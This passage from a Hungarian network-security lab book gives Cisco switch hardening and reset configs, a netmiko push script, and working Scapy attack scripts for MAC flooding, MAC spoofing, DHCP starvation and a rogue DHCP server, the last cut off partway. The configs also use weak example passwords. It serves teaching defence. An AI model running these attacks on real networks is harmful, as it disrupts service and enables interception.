      FastEthernet0/3:
        - spanning-tree bpduguard enable
        - spanning-tree guard root
    post:
      - show spanning-tree summary
      - show spanning-tree inconsistentports
  S2:
    global:
      - spanning-tree vlan 10 root secondary
    interfaces:
      FastEthernet0/1:
        - spanning-tree bpduguard enable

# ------------------------------------------------------------------
# 7. VLAN hopping (DTP) -> DTP TILTÁSA + nem használt portok lezárása
# ------------------------------------------------------------------
vlan-hop:
  S1:
    global:
      # CDP-t a 8. fázis (hardening) kapcsold ki, hogy a 8. felderítés fázisonként
      # resetelt, tiszta baseline-ról még működjön.
      - lldp run
    interfaces:
      FastEthernet0/1:
        - switchport nonegotiate
        - switchport mode access
        - switchport access vlan 10
      FastEthernet0/3:
        - switchport nonegotiate
        - switchport mode access
        - switchport access vlan 10
      FastEthernet0/24:
        - switchport nonegotiate
      range Fa0/4 - 23:
        - shutdown
        - switchport mode access
        - switchport access vlan 999
  S2:
    global:
      - lldp run
    interfaces:
      FastEthernet0/1:
        - switchport nonegotiate
        - switchport mode access
      range Fa0/2 - 23:
        - shutdown
        - switchport access vlan 999

# ------------------------------------------------------------------
# 8. CDP felderítés + Telnet -> SWITCH HARDENING
# ------------------------------------------------------------------
hardening:
  S1:
    global:
      - no cdp run
      - no ip http server
      - service password-encryption
      - enable secret cisco123
      - ip ssh version 2
      - line console 0
      - password conpass
      - login
      - exit
      - line vty 0 4
      - transport input ssh
      - login local
      - exec-timeout 5 0
      - exit
    post:
      - show cdp
      - show ip ssh
  S2:
    global:
      - no cdp run
      - ip ssh version 2
      - line vty 0 4
      - transport input ssh
      - login local
      - exit

# ------------------------------------------------------------------
# 9. Double-tagging -> NATIV VLAN HARDENING + PRUNING
# ------------------------------------------------------------------
native-vlan-hardening:
  S1:
    global:
      - vlan 999
      - name NATIVE_BLACKHOLE
      - exit
    interfaces:
      FastEthernet0/24:
        - switchport mode trunk
        - switchport trunk native vlan 999
        - switchport trunk allowed vlan 10,20,99
    post:
      - show interfaces trunk
  S2:
    global:
      - vlan 999
      - name NATIVE_BLACKHOLE
      - exit
    interfaces:
      FastEthernet0/24:
        - switchport mode trunk
        - switchport trunk native vlan 999
        - switchport trunk allowed vlan 10,20,99
    post:
      - show interfaces trunk

# ------------------------------------------------------------------
# 10. IP spoofing -> IP SOURCE GUARD (kötelezően a dhcp-snooping UTÁN!)
# ------------------------------------------------------------------
ip-source-guard:
  S1:
    interfaces:
      FastEthernet0/1:
        - ip verify source
      FastEthernet0/3:
        - ip verify source
        - switchport port-security
        - switchport port-security maximum 1
    post:
      - show ip verify source
      - show ip source binding
  S2:
    global:
      # PC-W statikus IP-je nincs DHCP-bindingban — statikus source binding kell,
      # különben az ip verify source minden csomagját eldobja.
      # A MAC-et a push_config.py interaktívan kérdezi be a feltöltéskor.
      - ip source binding {pc_w_mac} vlan 20 172.16.20.10 interface FastEthernet0/1
    interfaces:
      FastEthernet0/1:
        - ip verify source
    post:
      - show ip verify source
      - show ip source binding

# ------------------------------------------------------------------
# 11. LLDP felderítés -> LLDP TILTÁSA USER-PORTOKON
# Megjegyzés: platformfüggő — egyes IOS-buildeken csak globális
# 'no lldp run' létezik. Első alkalommal teszteld a saját IOS-odon!
# ------------------------------------------------------------------
lldp-hardening:
  S1:
    interfaces:
      FastEthernet0/1:
        - no lldp transmit
        - no lldp receive
      FastEthernet0/3:
        - no lldp transmit
        - no lldp receive
    post:
      - show lldp interface FastEthernet0/1
      - show lldp neighbors
  S2:
    interfaces:
      FastEthernet0/1:
        - no lldp transmit
        - no lldp receive
    post:
      - show lldp interface FastEthernet0/1

# ------------------------------------------------------------------
# 12. ICMP-redirect MITM -> REDIRECT TILTÁSA A ROUTEREN
# ------------------------------------------------------------------
icmp-redirect:
  R1:
    interfaces:
      GigabitEthernet0/1.10:
        - no ip redirects
      GigabitEthernet0/1.20:
        - no ip redirects
      GigabitEthernet0/1.99:
        - no ip redirects
    post:
      - show ip interface GigabitEthernet0/1.10 | include redirects
```

## 16/b. `configs/reset.yml` — explicit fázis-előkészítés

Minden fázis tiszta baseline-ról indul. A `python push_config.py inventory.yml --prepare <N>` parancs sorrendben a következőket tölti fel: `configs/reset.yml` → `configs/baseline.yml` → az `1..N-1` fázisok védelmei. A `reset.yml` ezért **minden mitigationt kikapcsol**, és megtisztítja a dinamikus MAC/DHCP/DAI/STP állapotokat. A PC-W statikus bindingjéhez tartozó `{pc_w_mac}` értéket a `push_config.py` a 10. fázistól (a `--prepare 10` és a védelem pushjánál is) interaktívan kérdezi be; fájlba vagy inventory mezőbe nem kerül.

``` yaml
# ------------------------------------------------------------------
# Explicit fázis-előkészítő reset: a mitigations.yml ÁLTAL BEÁLLÍTOTT
# védelek kikapcsolása (a 8. fázis console/SSH/jelszó-titkosítás állapotát is,
# hogy a reset+baseline determinisztikus legyen) + dinamikus állapotok tisztítása.
# A push_config.py --prepare N ezt tölti fel elsőként, majd a baseline-t
# és az 1..N-1. fázis védelmeit. A {pc_w_mac} értékét a pusher csak a 10.
# fázistól (amikor a statikus binding már releváns) kérdezi be.
# ------------------------------------------------------------------
S1:
  global:
    - no ip dhcp snooping
    - no ip arp inspection vlan 10
    - no spanning-tree vlan 10 root primary
    - cdp run
    - ip http server
    - no service password-encryption
    - no ip ssh version 2
    - line console 0
    - no login
    - no password
    - exit
    - line vty 0 4
    - transport input telnet ssh
    - exit
  interfaces:
    GigabitEthernet0/1:
      - no ip dhcp snooping trust
      - no ip arp inspection trust
      - no switchport nonegotiate
    FastEthernet0/1:
      - no switchport port-security
      - no ip verify source
      - no ip arp inspection limit rate 15
      - no spanning-tree bpduguard enable
      - no switchport nonegotiate
      - lldp transmit
      - lldp receive
      - no shutdown
    FastEthernet0/3:
      - no switchport port-security
      - no switchport port-security maximum 1
      - no ip verify source
      - no ip dhcp snooping limit rate 5
      - no ip arp inspection limit rate 15
      - no spanning-tree bpduguard enable
      - no spanning-tree guard root
      - no switchport nonegotiate
      - lldp transmit
      - lldp receive
      - no shutdown
    FastEthernet0/24:
      - no ip dhcp snooping trust
      - no ip arp inspection trust
      - no switchport nonegotiate
      - switchport trunk native vlan 10
      - switchport trunk allowed vlan 1,10,20,99
    range Fa0/4 - 23:
      - no shutdown
      - switchport access vlan 1
  post:
    - clear mac address-table dynamic
    - clear ip dhcp snooping binding
    - clear ip arp inspection statistics
    - clear spanning-tree detected-protocols

S2:
  global:
    - no ip dhcp snooping
    - no ip arp inspection vlan 10
    - no spanning-tree vlan 10 root secondary
    - cdp run
    - no service password-encryption
    - no ip ssh version 2
    - no ip source binding {pc_w_mac} vlan 20 172.16.20.10 interface FastEthernet0/1
    - line vty 0 4
    - transport input telnet ssh
    - exit
  interfaces:
    FastEthernet0/1:
      - no switchport port-security
      - no ip verify source
      - no spanning-tree bpduguard enable
      - no switchport nonegotiate
      - lldp transmit
      - lldp receive
    FastEthernet0/24:
      - no ip dhcp snooping trust
      - no ip arp inspection trust
      - no switchport nonegotiate
      - switchport trunk native vlan 10
      - switchport trunk allowed vlan 1,10,20,99
    range Fa0/2 - 23:
      - no shutdown
      - switchport access vlan 1
  post:
    - clear mac address-table dynamic
    - clear ip dhcp snooping binding
    - clear ip arp inspection statistics
    - clear spanning-tree detected-protocols

R1:
  interfaces:
    GigabitEthernet0/1.10:
      - ip redirects
    GigabitEthernet0/1.20:
      - ip redirects
    GigabitEthernet0/1.99:
      - ip redirects
  post:
    - clear ip dhcp binding *
```

## 17. `push_config.py` — YAML-ból Cisco-ra töltő (netmiko)

Ez a szkript olvassa be az `inventory.yml`-t és a kiválasztott konfigurációs YAML-t, majd SSH-n feltölti az eszközökre. **Már a repóban van, és nem kell módosítanod** — csak futtatod. (A tartalma referenciaként itt is megvan.)

``` python
#!/usr/bin/env python3
"""YAML-ban definiált konfiguráció feltöltése Cisco eszközökre.

Használat:
    python push_config.py inventory.yml configs/baseline.yml
    python push_config.py inventory.yml configs/mitigations.yml port-security
    python push_config.py inventory.yml configs/mitigations.yml   # minden szekció
    python push_config.py inventory.yml configs/baseline.yml --dry-run
    python push_config.py inventory.yml --prepare 11               # fázis előkészítése

A --prepare N a fázisonkénti reset mechanizmus: reset.yml -> baseline.yml ->
az 1..N-1. fázis védelmei. A {kulcs} placeholdereket a szkript az inventory.yml
mezőiből, illetve — ha hiányoznak — interaktívan kéri be. A PC-W MAC-címét
(`{pc_w_mac}`, az ip-source-guard statikus bindingjához) **mindig interaktívan**
kérdezi be; nem lehet inventory-mezővel vagy CLI-kapcsolóval megadni.

Megjegyzés: a pusher NEM szúr be automatikus 'exit'-et a konténerparancsok
után — a YAML-ban azok explicit módon szerepelnek.
"""
import argparse
import copy
import re
import sys
from pathlib import Path

import yaml


# Egy eszköz-konfigban ezek a (opcionális) kulcsok fordulhatnak elő.
CONFIG_KEYS = {"global", "dhcp_pool", "interfaces", "post"}

# A fázisokhoz tartozó védelmi szekciók (a 10 szekció 12 fázisra van szétosztva).
PHASE_SECTIONS = {
    1: "port-security", 2: "port-security",
    3: "dhcp-snooping", 4: "dhcp-snooping",
    5: "dai", 6: "stp-guard", 7: "vlan-hop", 8: "hardening",
    9: "native-vlan-hardening", 10: "ip-source-guard",
    11: "lldp-hardening", 12: "icmp-redirect",
}

PLACEHOLDER_RE = re.compile(r"\{([a-zA-Z_][a-zA-Z0-9_]*)\}")
MAC_RE = re.compile(r"^(?:[0-9a-fA-F]{2}[:-]){5}[0-9a-fA-F]{2}$|^[0-9a-fA-F]{12}$|^[0-9a-fA-F]{4}\.[0-9a-fA-F]{4}\.[0-9a-fA-F]{4}$")


def parse_interface_key(key: str):
    """'range Fa0/4 - 23' -> ('interface range', 'Fa0/4 - 23')"""
    if key.startswith("range "):
        return "interface range", key[len("range "):].strip()
    return "interface", key


def is_device_cfg(body) -> bool:
    """Igaz, ha a `body` egy eszköz-konfig (global/interfaces/dhcp_pool/post
    kulcsokkal), nem pedig egy szekció (ami eszközneveket tartalmaz)."""
    return isinstance(body, dict) and bool(set(body.keys()) & CONFIG_KEYS)


def build_tasks(config: dict, section_filter: str = None):
    """A két konfig-szerkezetet egységes (szekció, eszköz, konfig) listává
    normalizálja, majd opcionálisan szűri. Üres/sérült YAML-nál egyértelmű hibát
    ad, nem próbálja meg eszköz-konfigként feldolgozni a metadata-t."""
    if not isinstance(config, dict) or not config:
        raise ValueError("A konfiguráció üres vagy nem dictionary.")

    flat = all(is_device_cfg(body) for body in config.values())
    tasks = []
    if flat:
        for device_name, device_cfg in config.items():
            tasks.append((None, device_name, device_cfg))
    else:
        for section_name, section_cfg in config.items():
            if not isinstance(section_cfg, dict):
                raise ValueError(
                    f"A(z) '{section_name}' szekció nem eszköz-konfigok "
                    f"(dict) tartalmaz — ellenőrizd a YAML szerkezetét."
                )
            for device_name, device_cfg in section_cfg.items():
                if not is_device_cfg(device_cfg):
                    raise ValueError(
                        f"A(z) '{section_name}/{device_name}' nem érvényes eszköz-konfig."
                    )
                tasks.append((section_name, device_name, device_cfg))

    if section_filter:
        tasks = [t for t in tasks
                 if (t[0] == section_filter) or (t[0] is None and t[1] == section_filter)]
    return tasks, flat


def _render(command: str, variables: dict) -> str:
    """{kulcs} placeholderek behelyettesítése. Ismeretlen kulcs esetén hiba,
    hogy a YAML soha ne tartalmazzon véletlenül kitöltetlen értéket."""
    def repl(match):
        key = match.group(1)
        if key not in variables:
            raise ValueError(
                f"Hiányzó érték a(z) '{{{key}}}' placeholderhez. "
                f"A push_config.py ezt interaktívan kérdezi be; ha nem lehet "
                f"kérdezni, ellenőrizd az inventory.yml-t."
            )
        return str(variables[key])
    return PLACEHOLDER_RE.sub(repl, command)


def device_command_plan(device_cfg: dict, variables: dict = None):
    """Egy eszköz-konfig parancsait adja vissza rendezett lépésekben.

    Visszatér: (kind, label, commands) listával, ahol a `kind` vagy 'config',
    vagy 'show'. A dry-run és a tesztek ebből dolgoznak, hogy ne kelljen
    tényleges eszközhöz csatlakozni. A `variables` opcionális; ha meg van
    adva, a parancsokban lévő {placeholder} értékeket behelyettesíti."""
    variables = variables or {}
    plan = []
    for section in ("global", "dhcp_pool"):
        cmds = [_render(c, variables) for c in device_cfg.get(section, [])]
        if cmds:
            plan.append(("config", section, cmds))

    for if_key, if_cmds in device_cfg.get("interfaces", {}).items():
        enter, target = parse_interface_key(if_key)
        rendered = [_render(c, variables) for c in if_cmds]
        plan.append(("config", f"{enter} {target}",
                     [_render(f"{enter} {target}", variables)] + rendered))

    for cmd in device_cfg.get("post", []):
        rendered = _render(cmd, variables)
        plan.append(("show", rendered, [rendered]))
    return plan


def render_plan(device_name: str, device_cfg: dict, variables: dict = None) -> str:
    """A feltöltendő parancsok ember-olvasható kiírása (dry-run)."""
    lines = [f"=== {device_name} (dry-run, nincs kapcsolat) ==="]
    for kind, label, cmds in device_command_plan(device_cfg, variables):
        if kind == "config":
            lines.append(f"[config] {label}")
            lines.extend(f"  {c}" for c in cmds)
        else:
            lines.append(f"[show]   {label}")
    return "\n".join(lines)


def push_device(inventory: dict, device_name: str, device_cfg: dict,
                save: bool = True, variables: dict = None):
    # A netmiko csak tényleges push esetén kell; a dry-run/tesztek így nem
    # függnek tőle.
    from netmiko import ConnectHandler
    from netmiko.exceptions import NetmikoBaseException
    from paramiko.ssh_exception import SSHException

    if device_name not in inventory.get("devices", {}):
        print(f"[HIBA] A(z) '{device_name}' eszköz nincs az inventory.yml "
              f"'devices' listájában — kihagyva.")
        return False
    params = dict(inventory["devices"][device_name])
    host = params.get("host", "<nincs host>")
    print(f"\n=== {device_name} ({host}) ===")
    try:
        conn = ConnectHandler(**params)
    except (NetmikoBaseException, SSHException, OSError) as e:
        print(f"[HIBA] {device_name}: {e}")
        return False

    ok = True
    try:
        for kind, label, cmds in device_command_plan(device_cfg, variables):
            if kind == "config":
                conn.send_config_set(cmds)
                print(f"[OK] {device_name}: {label} ({len(cmds)} sor)")
            else:
                out = conn.send_command(cmds[0])
                print(f"--- {label} ---\n{out}\n")

        if save and ok:
            conn.save_config()
            print(f"[OK] {device_name}: write memory")
    except Exception as e:
        print(f"[HIBA] {device_name}: {e}")
        ok = False
    finally:
        try:
            conn.disconnect()
        except Exception:
            pass
    return ok


def _load_yaml(path: str):
    with open(path, encoding="utf-8") as f:
        return yaml.safe_load(f)


def _ensure_utf8_stdout():
    """Magyar kiírások Windows konzolon is UTF-8-asak legyenek."""
    reconfigure = getattr(sys.stdout, "reconfigure", None)
    if reconfigure:
        try:
            reconfigure(encoding="utf-8")
        except (ValueError, OSError):
            pass


def normalize_mac(value: str) -> str:
    """MAC-cím elfogadása : / - / pontosított alakban, IOS-formátumra konvertálva."""
    value = value.strip().lower()
    if not MAC_RE.fullmatch(value):
        raise ValueError("Érvénytelen MAC-cím. Példa: aa:bb:cc:dd:ee:ff")
    octets = re.findall(r"[0-9a-f]{2}", value)
    if len(octets) != 6:
        raise ValueError("Érvénytelen MAC-cím. Példa: aa:bb:cc:dd:ee:ff")
    return f"{octets[0]}{octets[1]}.{octets[2]}{octets[3]}.{octets[4]}{octets[5]}"


def _ask(name: str) -> str:
    """Egy hiányzó placeholder értékének interaktív bekérése."""
    if name == "pc_w_mac":
        print("[*] A PC-W statikus IP-source-bindingjához meg kell adni a NIC MAC-címét.")
        print("    Linux/macOS: ip link show  /  ifconfig en0")
        print("    Windows:     ipconfig /all  ->  Physical Address")
        for _ in range(3):
            raw = input("PC-W MAC (pl. aa:bb:cc:dd:ee:ff): ").strip()
            try:
                return normalize_mac(raw)
            except ValueError as e:
                print(f"[HIBA] {e}", file=sys.stderr)
        raise ValueError("Többször hibás MAC-cím — a feltöltés megszakítva.")
    return input(f"Add meg a(z) '{name}' értékét: ").strip()


def collect_placeholders(tasks) -> set:
    """A felülötendő parancsokban szereplő placeholder-kulcsok halmaza."""
    found = set()
    for _section, _device, cfg in tasks:
        commands = list(cfg.get("global", [])) + list(cfg.get("dhcp_pool", []))
        commands += list(cfg.get("post", []))
        for cmds in cfg.get("interfaces", {}).values():
            commands += list(cmds)
        for command in commands:
            found.update(PLACEHOLDER_RE.findall(command))
    return found


def resolve_variables(inventory: dict, needed: set, interactive: bool = True) -> dict:
    """Inventory + interaktív kérdések alapján előállítja a placeholder-értékeket.

    A PC-W MAC-címét szándékosan nem lehet inventory mezőből vagy CLI-kapcsolóval
    megadni: a hallgatónak minden érintett futtatáskor be kell írnia.
    """
    variables = {k: v for k, v in inventory.items() if k != "devices"}
    for name in sorted(needed):
        if name == "pc_w_mac":
            if not interactive:
                raise ValueError(
                    "A PC-W MAC-címét interaktívan kell megadni. "
                    "Futtasd terminálból: python push_config.py ..."
                )
            variables[name] = _ask(name)
            continue
        if name in variables and str(variables[name]).strip():
            continue
        if not interactive:
            raise ValueError(
                f"A(z) '{name}' értékét interaktívan kell megadni. "
                f"Futtasd terminálból: python push_config.py ..."
            )
        variables[name] = _ask(name)
    return variables


def _drop_interactive_commands(device_cfg: dict, names: set) -> dict:
    """Egy eszköz-konfig másolata, a megadott placeholder-eket tartalmazó
    parancsok nélkül. A reset 1–9. fázisban nem kér MAC-címet."""
    clone = copy.deepcopy(device_cfg)
    for key in ("global", "dhcp_pool", "post"):
        clone[key] = [cmd for cmd in clone.get(key, [])
                      if not (set(PLACEHOLDER_RE.findall(cmd)) & names)]
    clone["interfaces"] = {
        iface: [cmd for cmd in cmds
                if not (set(PLACEHOLDER_RE.findall(cmd)) & names)]
        for iface, cmds in clone.get("interfaces", {}).items()
    }
    return clone


def prepare_tasks(root: Path, phase: int):
    """Fázis előkészítése: reset -> baseline -> az előző fázisok védelmei."""
    if phase not in PHASE_SECTIONS:
        raise ValueError(f"Nincs ilyen fázis: {phase} (1-12 engedélyezett).")
    config_dir = root / "configs"
    reset = _load_yaml(str(config_dir / "reset.yml"))
    baseline = _load_yaml(str(config_dir / "baseline.yml"))
    mitigations = _load_yaml(str(config_dir / "mitigations.yml"))

    # A statikus PC-W binding törlése csak a 10. fázistól releváns; az első
    # kilenc fázis így nem kér feleslegesen MAC-címet (dry-run/CI is megy).
    tasks = []
    for device, cfg in reset.items():
        if phase < 10:
            cfg = _drop_interactive_commands(cfg, {"pc_w_mac"})
        tasks.append((None, device, cfg))
    tasks += [(None, device, cfg) for device, cfg in baseline.items()]
    previous = []
    for n in range(1, phase):
        section = PHASE_SECTIONS[n]
        if section not in previous:
            previous.append(section)
    for section in previous:
        for device, cfg in mitigations[section].items():
            tasks.append((section, device, cfg))
    return tasks


def main(argv=None):
    _ensure_utf8_stdout()
    parser = argparse.ArgumentParser(
        description="YAML-ban definiált Cisco konfiguráció feltöltése (netmiko)."
    )
    parser.add_argument("inventory", help="inventory.yml útvonala")
    parser.add_argument("config", nargs="?", default=None,
                        help="baseline.yml vagy mitigations.yml")
    parser.add_argument("filter", nargs="?", default=None,
                        help="szekció- (mitigations) vagy eszköznév (baseline)")
    parser.add_argument("--prepare", type=int, metavar="N", default=None,
                        help="fázis előkészítése: reset + baseline + 1..N-1 védelmek")
    parser.add_argument("--dry-run", action="store_true",
                        help="csak kiírja a parancsokat, nem csatlakozik")
    args = parser.parse_args(argv)

    inventory = _load_yaml(args.inventory)

    if args.prepare is not None:
        if args.config or args.filter:
            parser.error("--prepare nem használható config/filter argumentummal")
        root = Path(args.inventory).resolve().parent
        try:
            tasks = prepare_tasks(root, args.prepare)
        except (ValueError, OSError, yaml.YAMLError) as e:
            print(f"[HIBA] {e}", file=sys.stderr)
            sys.exit(1)
        flat = True
        print(f"\n########## FÁZIS ELŐKÉSZÍTÉSE: {args.prepare} ##########")
    else:
        if not args.config:
            parser.error("meg kell adni a config fájlt vagy a --prepare N kapcsolót")
        config = _load_yaml(args.config)
        try:
            tasks, flat = build_tasks(config, args.filter)
        except ValueError as e:
            print(f"[HIBA] {e}", file=sys.stderr)
            sys.exit(1)

    if flat and args.filter:
        print(f"[MEGJEGYZÉS] A(z) '{args.config}' lapos (eszköz-szintű) fájl; "
              f"a(z) '{args.filter}' szűrőt eszköznévként értelmezem.")

    if args.filter and not tasks:
        print(f"[HIBA] A(z) '{args.filter}' szűrőre nincs találat a(z) "
              f"'{args.config}' fájlban.")
        sys.exit(1)

    # Interaktív placeholder-feloldás: a MAC-et akkor kérdezzük be, amikor
    # tényleg szükséges (pl. az ip-source-guard statikus bindingje).
    try:
        variables = resolve_variables(
            inventory, collect_placeholders(tasks),
            interactive=sys.stdin.isatty(),
        )
    except ValueError as e:
        print(f"[HIBA] {e}", file=sys.stderr)
        sys.exit(1)

    if args.dry_run:
        current_section = object()
        for section_name, device_name, device_cfg in tasks:
            if section_name is not None and section_name != current_section:
                print(f"\n########## SZEKCIÓ: {section_name} ##########")
                current_section = section_name
            print(render_plan(device_name, device_cfg, variables))
        print("\nKész (dry-run): semmi nem került feltöltésre.")
        return

    failures = []
    current_section = object()  # szekció-fejléc csak változáskor
    for section_name, device_name, device_cfg in tasks:
        if section_name is not None and section_name != current_section:
            print(f"\n########## SZEKCIÓ: {section_name} ##########")
            current_section = section_name
        if not push_device(inventory, device_name, device_cfg, variables=variables):
            label = f"{section_name}/{device_name}" if section_name else device_name
            failures.append(label)

    if failures:
        print(f"\nSIKERTELEN: {', '.join(failures)}")
        sys.exit(2)
    print("\nKész.")


if __name__ == "__main__":
    main()
```

## 18. `verify.py` — automatizált ellenőrzés

Ez a szkript **már a repó gyökerében van** (`verify.py`) — nem kell létrehoznod. 30 ellenőrzést futtat, és megnézi, hogy minden védelmi beállítás a helyén van-e. **Nem ad jegyet és nem pontoz** — csak felsorolja, melyik ellenőrzés ment át (Pipa) és melyik nem (Hiba). Futtatása (a részletek a 24. fejezetben):

``` bash
python verify.py inventory.yml              # ellenőrzés
python verify.py inventory.yml --verbose    # nyers show-kimenetekkel (hibakereséshez)
python verify.py inventory.yml --json eredmeny.json   # gépi kiértékeléshez
python verify.py inventory.yml --only S1    # csak egy eszköz
```

## 19. A 12 támadó szkript (`attacker/`)

Mind a 12 szkript **már a repóban van** az `attacker/` mappában — nem kell létrehoznod. Mindegyik a **támadó gépen (ATTACKER)** fut, Linuxon/macOS-en root, Windowson rendszergazda joggal; a fejlécében (docstring) ott a pontos futtatási parancs mindhárom platformra. (A tartalmuk referenciaként itt is megvan — és a `tests/test_book_script_sync.py` folyamatosan ellenőrzi, hogy a könyv másolatai megegyezzenek a repóval.)

**Interfész kiválasztása.** A szkriptek első argumentuma az interfész, de **opcionális**: ha nem adod meg, az `attacker/_common.py` az első nem-loopback kártyát használja. A tényleges nevet így nézheted meg minden platformon:

``` bash
python -c "from scapy.all import get_if_list; print(get_if_list())"
```

| Platform | Tipikus interfész | Megjegyzés |
|---|---|---|
| Linux | `eth0`, `ens33` | `ip link show` |
| macOS | `en0`, `en1` | `networksetup -listallhardwareports` |
| Windows | `Ethernet`, `Wi-Fi` | Npcap telepítése után a pontos Npcap-név (`\Device\NPF_{...}`) is elfogadható |

### 19.1 `mac_flood.py` — MAC address table overflow (1. fázis)

Mire használod: véletlen forrás-MAC-okkal elárasztja a switch MAC-tábláját. A keretek **cél‑MAC‑e a gateway unicast címe**, így a switch csak akkor küldi őket minden portra, ha a CAM megtelt. Broadcast cél esetén a switch úgyis minden portra továbbítana — az önmagában nem bizonyítana hub‑módot.

``` python
#!/usr/bin/env python3
r"""MAC flooding: véletlen forrás-MAC-okkal tölti a CAM-táblát.

A keretek cél-MAC-e a gateway unicast MAC-e (alapértelmezés: ARP-feloldás),
így a switch csak akkor küldi őket minden portra, ha a CAM megtelt.
Broadcast cél esetén a switch úgyis minden portra továbbítana, ezért az
önmagában nem bizonyítaná a hub-módot.

Futtatás (Linux/macOS): sudo python mac_flood.py eth0 10000 [gateway_mac]
Futtatás (Windows): emelt szintű PowerShellben
  & .\.venv\Scripts\python.exe attacker\mac_flood.py "Ethernet" 10000 [gateway_mac]

Az interfész első argumentuma opcionális: megadás nélkül a szkript az első
nem-loopback interfészt választja (eth0 / en0 / Ethernet).
"""
import random, sys
from scapy.all import Ether, IP, UDP, sendp, conf

from _common import pick_iface, ensure_utf8_stdout, ensure_privileges, gateway_mac

GATEWAY_IP = "172.16.10.1"
ATTACKER_IP = "172.16.10.66"


def rand_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.getrandbits(8) for _ in range(5))


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    count = int(sys.argv[2]) if len(sys.argv) > 2 else 10000
    conf.iface = iface
    dst_mac = sys.argv[3] if len(sys.argv) > 3 else gateway_mac(GATEWAY_IP)
    if not dst_mac:
        print("[HIBA] Nem sikerült feloldani a gateway MAC-ét. Add meg 3. argumentumként: "
              "python mac_flood.py <iface> 10000 <gateway-mac>", file=sys.stderr)
        sys.exit(1)
    print(f"[*] MAC flood indul: {count} keret a(z) {iface}-n, cél MAC: {dst_mac} ...")
    for i in range(count):
        sendp(Ether(src=rand_mac(), dst=dst_mac) /
              IP(src=ATTACKER_IP, dst=GATEWAY_IP) / UDP(dport=9), verbose=0)
        if (i + 1) % 1000 == 0:
            print(f"[+] elküldve: {i + 1}")
    print("[!] Kész. Nézd: 'show mac address-table count' a switchen.")


if __name__ == "__main__":
    main()
```

### 19.2 `mac_spoof.py` — MAC spoofing (2. fázis)

Mire használod: a legit áldozat MAC-címét veszi fel, hogy a sticky port-security violationt váltson ki.

``` python
#!/usr/bin/env python3
r"""A legit áldozat MAC-címét veszi fel a támadó — a port security
sticky-listája miatt violation lép fel.

Futtatás (Linux/macOS): sudo python mac_spoof.py eth0 <PC-V-MAC>
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\mac_spoof.py "Ethernet" <PC-V-MAC>
"""
import sys, time
from scapy.all import Ether, ARP, sendp, conf

from _common import pick_iface, ensure_utf8_stdout, ensure_privileges


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    victim_mac = sys.argv[2] if len(sys.argv) > 2 else None
    if not victim_mac:
        print("[HIBA] Hiányzó az áldozat MAC-címe. "
              "Használat: python mac_spoof.py <iface> <PC-V-MAC>", file=sys.stderr)
        sys.exit(1)
    conf.iface = iface
    frame = Ether(src=victim_mac, dst="ff:ff:ff:ff:ff:ff") / \
            ARP(op=1, hwsrc=victim_mac, psrc="172.16.10.77", pdst="172.16.10.1")
    print(f"[*] ARP Request a spoofolt MAC-címmel ({victim_mac}) a(z) {iface}-n...")
    for _ in range(20):
        sendp(frame, verbose=0)
        time.sleep(0.5)
    print("[!] Kész. Ellenőrizd: 'show port-security' + syslog.")


if __name__ == "__main__":
    main()
```

### 19.3 `dhcp_starve.py` — DHCP starvation (3. fázis)

Mire használod: egyedi ügyfél-MAC-okkal küldött DISCOVER-ekkel kimeríti a DHCP-poolt.

``` python
#!/usr/bin/env python3
r"""Kimeríti a DHCP-poolt egyedi ügyfél-MAC-okkal küldött DISCOVER-ekkel.

Futtatás (Linux/macOS): sudo python dhcp_starve.py eth0 250
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\dhcp_starve.py "Ethernet" 250
"""
import random, sys
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges


def rand_client_mac():
    """Véletlen 6 bájtos ügyfél-MAC a BOOTP.chaddr-hoz (a DHCP szerver
    az első 6 bájtot használja kliens-azonosítóként)."""
    return bytes(random.getrandbits(8) for _ in range(6))


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    n = int(sys.argv[2]) if len(sys.argv) > 2 else 250
    conf.iface = iface
    real_mac = mac_of(iface)
    print(f"[*] {n} DHCPDISCOVER különböző ügyfél-MAC-okkal a(z) {iface}-n...")
    print("    (a keret L2 forrás-MAC-je változatlan, így a port-security nem lép közbe)")
    for i in range(n):
        # A BOOTP hlen=6, ezért a szerver csak az első 6 bájtot nézi:
        # ott minden DISCOVERnek más MAC-nak kell lennie.
        chaddr = rand_client_mac().ljust(16, b"\x00")
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=real_mac) /
              IP(src="0.0.0.0", dst="255.255.255.255") / UDP(sport=68, dport=67) /
              BOOTP(chaddr=chaddr, xid=random.randint(1, 2**32 - 1), flags=0x8000) /
              DHCP(options=[("message-type", "discover"),
                            ("param_req_list", [1, 3, 6, 15, 51]), "end"]),
              verbose=0)
        if (i + 1) % 25 == 0:
            print(f"[+] {i + 1} DISCOVER elküldve")
    print("[!] Kész. Nézd: 'show ip dhcp binding' az R1-en.")


if __name__ == "__main__":
    main()
```

### 19.4 `rogue_dhcp.py` — DHCP spoofing (4. fázis)

Mire használod: hamis DHCP-szerver, amely az OFFER-ben a támadót adja gateway-nek és DNS-nek.

``` python
#!/usr/bin/env python3
r"""Rogue DHCP server: OFFER/ACK csomagokkal a támadót hirdeti gateway-nek és DNS-nek.
DHCP Snooping után ezek az untrusted porton eldobódnak.

Futtatás (Linux/macOS): sudo python rogue_dhcp.py eth0 [rogue_ip] [gateway_ip]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\rogue_dhcp.py "Ethernet" [rogue_ip] [gateway_ip]

  rogue_ip    - DHCP server id / forrás-IP (alapértelmezés: az interfész IP-e)
  gateway_ip  - a klienseknek átadott gateway/DNS (alapértelmezés: rogue_ip)
"""
import sys
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp, sniff, conf

from _common import pick_iface, mac_of, ip_of, sniff_forever, ensure_utf8_stdout, ensure_privileges

POOL = [f"172.16.10.{i}" for i in range(100, 200)]
assigned = {}


def _dhcp_options(pkt):
    if not pkt.haslayer(DHCP):
        return {}
